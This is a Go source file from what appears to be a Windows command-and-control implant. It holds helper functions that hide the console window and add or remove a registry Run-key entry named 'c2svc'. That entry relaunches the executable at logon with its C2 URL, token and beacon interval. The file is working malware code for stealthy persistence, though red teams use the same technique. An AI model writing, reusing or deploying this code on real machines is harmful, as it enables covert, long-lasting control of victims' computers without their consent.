//go:build windows

package main

import (
	"context"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"syscall"
	"time"

	"golang.org/x/sys/windows/registry"
)

func withTimeout(d time.Duration) (context.Context, context.CancelFunc) {
	return context.WithTimeout(context.Background(), d)
}

// hideWindow keeps cmd.exe from flashing a console when the implant runs detached.
func hideWindow(c *exec.Cmd) {
	if c.SysProcAttr == nil {
		c.SysProcAttr = &syscall.SysProcAttr{}
	}
	c.SysProcAttr.HideWindow = true
}

const runKey = `Software\Microsoft\Windows\CurrentVersion\Run`

// installPersistence registers the current executable under HKCU Run.
func installPersistence() error {
	exe, err := os.Executable()
	if err != nil {
		return err
	}
	value := fmt.Sprintf("\"%s\" -c2 \"%s\" -token \"%s\" -interval %d", exe, baseURL, enroll, interval)
	k, _, err := registry.CreateKey(registry.CURRENT_USER, runKey, registry.SET_VALUE)
	if err != nil {
		return err
	}
	defer k.Close()
	return k.SetStringValue("c2svc", value)
}

// removePersistence deletes the HKCU Run entry if present.
func removePersistence() error {
	k, err := registry.OpenKey(registry.CURRENT_USER, runKey, registry.SET_VALUE)
	if err != nil {
		return err
	}
	defer k.Close()
	if err := k.DeleteValue("c2svc"); err != nil && !errors.Is(err, registry.ErrNotExist) {
		return err
	}
	return nil
}
